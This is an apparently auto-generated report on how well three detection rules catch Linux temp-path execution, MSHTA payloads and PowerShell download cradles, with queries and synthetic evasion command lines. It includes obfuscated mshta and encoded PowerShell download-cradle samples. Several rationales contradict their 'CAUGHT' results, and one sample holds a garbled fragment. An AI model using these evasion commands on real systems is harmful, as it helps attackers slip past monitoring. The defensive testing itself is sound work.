# AI Red-Team & False-Positive Stress-Test Report

*Generated: **2026-12-21 12:59 UTC** | Model: `gemini-3.5-flash-lite` | Every AI-generated synthetic log below is executed live against the Sigma rule evaluator.*

---
## Suspicious Linux Binary Execution from Temporary or Shared Memory Paths (`linux_tmp_or_shm_execution.yml`)
- **Platform:** `linux` | **Severity:** `MEDIUM` | **MITRE:** `T1036.005`, `T1059.004`
- **Deterministic Unit Tests:** **4/4 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where (FolderPath startswith "/tmp/" or FolderPath startswith "/dev/shm/" or FolderPath startswith "/var/tmp/") and (not(((InitiatingProcessFolderPath endswith "/apt" or InitiatingProcessFolderPath endswith "/apt-get" or InitiatingProcessFolderPath endswith "/dpkg" or InitiatingProcessFolderPath endswith "/yum" or InitiatingProcessFolderPath endswith "/dnf" or InitiatingProcessFolderPath endswith "/pip" or InitiatingProcessFolderPath endswith "/pip3") or (FolderPath contains "/tmp/go-build" or FolderPath contains "/tmp/pip-build" or FolderPath contains "/tmp/pytest-"))))
```
**Compiled Splunk SPL:**
```spl
FolderPath IN ("/tmp/*", "/dev/shm/*", "/var/tmp/*") NOT (InitiatingProcessFolderPath IN ("*/apt", "*/apt-get", "*/dpkg", "*/yum", "*/dnf", "*/pip", "*/pip3") OR FolderPath IN ("*/tmp/go-build*", "*/tmp/pip-build*", "*/tmp/pytest-*"))
```
### AI Stress-Test Scorecard: **45/100**
> **Blind-Spot Summary:** The rule is blind to malicious payloads executed out of non-monitored temporary paths (such as /run or /var/run) or invoked via interpreters where the primary Image is a trusted system binary.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Execution via interpreter wrapper using relative path traversal to bypass startswith checks | `python3 /tmp/../dev/shm/payload.py` | **BYPASSED (FN Risk)** | The Image does not start with /tmp/, /dev/shm/, or /var/tmp/, as python3 runs from /usr/bin/, executing the payload directly via interpreter argument instead of direct process execution of the temporary binary. |
| Staging executable in alternative ephemeral directory like /run/user or /dev/mqueue | `/run/user/1000/payload -c` | **BYPASSED (FN Risk)** | The rule strictly inspects /tmp/, /dev/shm/, and /var/tmp/. Utilizing /run/user or other ephemeral runtime locations completely bypasses the selection criteria. |
| Renaming build directory to bypass specific filter patterns | `/tmp/custom-go-build/b001/exe/service` | CAUGHT | The filter strictly checks for /tmp/go-build, so prefixing or modifying the temporary compilation path name to /tmp/custom-go-build escapes the exclusion list and triggers a false positive on a legitimate build or evades detection if unmonitored. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Ansible deployment runner executing temporary setup modules in /tmp | `/usr/bin/python3 /tmp/.ansible-tmp-171829/AnsiballZ_setup.py` | **FALSE POSITIVE HIT** | Configuration management and deployment tools frequently drop and execute python wrappers or scripts out of /tmp during automated remote execution. |
| System administration bash wrapper script executing from shared memory | `/dev/shm/maintenance.sh --clean` | **FALSE POSITIVE HIT** | Automated cron jobs or legacy admin scripts occasionally use RAM-backed filesystems for high-speed temporary file operations during routine maintenance. |
| Java application extracting and running native shared libraries or helper binaries from /tmp | `/tmp/jna--1298371/libjnidispatch.so` | **FALSE POSITIVE HIT** | Java Native Access (JNA) and similar frameworks automatically extract bundled native libraries into the system temporary directory for execution, causing frequent benign alerts. |

#### 3. Concrete Tuning & Hardening Recommendations
- Expand the path conditions to cover additional ephemeral directories such as /run, /run/user, and /dev/mqueue.
- Incorporate command-line and parent process exclusions for common administrative automation frameworks like ansible-runner, systemd-exec, and java runtime environments.
- Normalize path inputs or resolve relative path traversals before applying startswith checks to prevent evasion via directory traversal tricks.

---
## Suspicious MSHTA Remote Payload or Scriptlet Execution (`win_mshta_suspicious_execution.yml`)
- **Platform:** `windows` | **Severity:** `HIGH` | **MITRE:** `T1218.005`
- **Deterministic Unit Tests:** **4/4 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where FolderPath endswith "\\mshta.exe" and (ProcessCommandLine contains "http://" or ProcessCommandLine contains "https://" or ProcessCommandLine contains "javascript:" or ProcessCommandLine contains "vbscript:" or ProcessCommandLine contains ".hta") and (not((ProcessCommandLine contains "C:\\Windows\\System32\\" or ProcessCommandLine contains "C:\\Program Files\\")))
```
**Compiled Splunk SPL:**
```spl
FolderPath="*\\mshta.exe" ProcessCommandLine IN ("*http://*", "*https://*", "*javascript:*", "*vbscript:*", "*.hta*") NOT (ProcessCommandLine IN ("*C:\\Windows\\System32\\*", "*C:\\Program Files\\*"))
```
### AI Stress-Test Scorecard: **52/100**
> **Blind-Spot Summary:** The rule suffers from blind spots regarding UNC path execution (WebDAV/SMB shares), URL encoding of protocol schemes, and custom local staging paths outside standard directories that do not match the narrow list of explicit strings checked in the selection_args filter block.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Bypassing protocol check using UNC path execution to webDAV share | `mshta.exe \\10.10.10.10\share\payload.hta` | CAUGHT | The rule explicitly searches for http://, https://, javascript:, vbscript:, and .hta extensions. Using a UNC path directly bypasses the URL/scheme filters while still loading a remote payload. |
| Using case obfuscation and environment variable substitution for the system path filter | `C:\Windows\sySTEM32\mshta.exe http://127.0.0.1:80/evil.hta` | **BYPASSED (FN Risk)** | Depending on the SIEM query implementation, case sensitivity or specific path representations might fail the filter_system_paths condition or bypass the FolderPath endswith check. |
| Obfuscating the inline script protocol with URL encoding or alternate spacing | `mshta.exe javascr%69pt:eval(Strings.fromCharCode(...))` | **BYPASSED (FN Risk)** | URL encoding the protocol string causes exact substring checks for 'javascript:' to fail while remaining fully executable by the MSHTA interpreter. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Legacy internal application loading a local HTA file from a custom user profile directory | `mshta.exe C:\Users\Public\EnterpriseUtils\app.hta` | **FALSE POSITIVE HIT** | The rule excludes System32 and Program Files, but custom corporate applications often place helper utilities in shared user directories or C:\EnterpriseData\, triggering a false positive due to the .hta extension check. |
| Developer testing local intranet diagnostic pages using HTTP protocol | `mshta.exe http://localhost:8080/diag.hta` | **FALSE POSITIVE HIT** | Developers running local web servers for testing HTA files will trigger the http:// keyword requirement even though the traffic is entirely internal. |
| Automated software deployment tool running a configuration scriptlet via local network share | `mshta.exe http://internal-server/deploy/config.hta` | **FALSE POSITIVE HIT** | Internal update mechanisms and management tools sometimes pull HTA payloads over HTTP from internal distribution points. |

#### 3. Concrete Tuning & Hardening Recommendations
- Incorporate detection for common command-line arguments that indicate remote COM/scriptlet instantiation like 'script:' or 'GetObject' rather than relying solely on explicit URL schemes.
- Add normalization logic to the KQL query to account for URL encoding, capitalization variations, and obfuscation techniques.
- Expand the system path exclusion list to cover known legitimate administrative custom directories or tune based on parent process relationships (e.g., excluding trusted software deployment engines).

---
## Suspicious PowerShell Encoded or Download Cradle Execution (`win_powershell_encoded_download_cradle.yml`)
- **Platform:** `windows` | **Severity:** `HIGH` | **MITRE:** `T1059.001`, `T1105`
- **Deterministic Unit Tests:** **4/4 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where (FolderPath endswith "\\powershell.exe" or FolderPath endswith "\\pwsh.exe") and (ProcessCommandLine contains "Invoke-Expression" or ProcessCommandLine contains "IEX " or ProcessCommandLine contains "DownloadString" or ProcessCommandLine contains "DownloadFile" or ProcessCommandLine contains "FromBase64String" or ProcessCommandLine contains "-EncodedCommand" or ProcessCommandLine contains "-enc ") and (not((InitiatingProcessFolderPath endswith "\\IntuneManagementExtension.exe" or InitiatingProcessFolderPath endswith "\\CcmExec.exe")))
```
**Compiled Splunk SPL:**
```spl
FolderPath IN ("*\\powershell.exe", "*\\pwsh.exe") ProcessCommandLine IN ("*Invoke-Expression*", "*IEX *", "*DownloadString*", "*DownloadFile*", "*FromBase64String*", "*-EncodedCommand*", "*-enc *") NOT (InitiatingProcessFolderPath IN ("*\\IntuneManagementExtension.exe", "*\\CcmExec.exe"))
```
### AI Stress-Test Scorecard: **45/100**
> **Blind-Spot Summary:** The rule is easily bypassed using string concatenation, alternative download methods like Invoke-RestMethod or HttpClient, or obfuscated switches not explicitly listed. Furthermore, it lacks behavioral correlation to verify if a successful download or execution actually occurred.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Abbreviated switch and Invoke-WebRequest alias evasion | `powershell.exe -e cwB1AHIAbABKAD0AJwBoAHQAdABwADoALwAvAGwAbwBjAGEAbABoAG8AcwB0AC8AcwB0AGEAZwBlAC4AcABzADEAJwA7` | **BYPASSED (FN Risk)** | Uses the fully minimized -e switch instead of -enc or -EncodedCommand, and wraps base64 encoded payload that decodes to Invoke-WebRequest aliased as iwr piped to iex without containing the explicit blocked strings in plaintext. |
| String concatenation and alternate web object instantiation | `powershell.exe -Command "&([scriptblock]::Create(('I'+'EX')))(New-Object Net.WebClient).DownloadString('http:/` | CAUGHT | Splits the restricted IEX token into string fragments ('I' + 'EX') concatenated at runtime, preventing simple substring matches on the command line. |
| LOLBin indirection via MSBuild executing inline PowerShell with WebClient | `powershell.exe -NonInteractive -NoProfile (New-Object System.Net.WebClient).DownloadFile('http://10.0.0.5/payl` | CAUGHT | Executes standard WebClient DownloadFile using MSBuild as the parent process, evading basic parent image whitelists while avoiding explicit IEX terminology. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| DevOps CI/CD runner executing base64 encoded setup script | `pwsh.exe -EncodedCommand SwBuAHMAdABhAGwAbAAtAFAAY겠다는A...` | **FALSE POSITIVE HIT** | Automated pipeline runner executing encoded PowerShell commands for software provisioning, triggering the base64 detection criteria. |
| Enterprise software deployment tool executing download cradle | `powershell.exe -ExecutionPolicy Bypass -Command "(New-Object System.Net.WebClient).DownloadFile('https://inter` | **FALSE POSITIVE HIT** | Third-party endpoint management tool (BigFix) downloading and installing legitimate internal software packages using WebClient. |
| System administration diagnostic script referencing base64 conversion | `powershell.exe -File C:\Scripts\Export-Config.ps1 -ArgumentList [Convert]::FromBase64String` | **FALSE POSITIVE HIT** | Legitimate admin script passing FromBase64String as a parameter or function reference during configuration backups. |

#### 3. Concrete Tuning & Hardening Recommendations
- Incorporate regex-based matching for command-line arguments to handle whitespace obfuscation, caret escaping, and string concatenation.
- Expand the parent process exclusion list beyond Intune and SCCM to include standard corporate automation runners and deployment agents like BigFix and Tanium.
- Correlate PowerShell process creations with downstream network connections and anomalous child processes (such as cmd.exe or rundll32.exe spawned by powershell.exe) to reduce false positives and confirm execution.
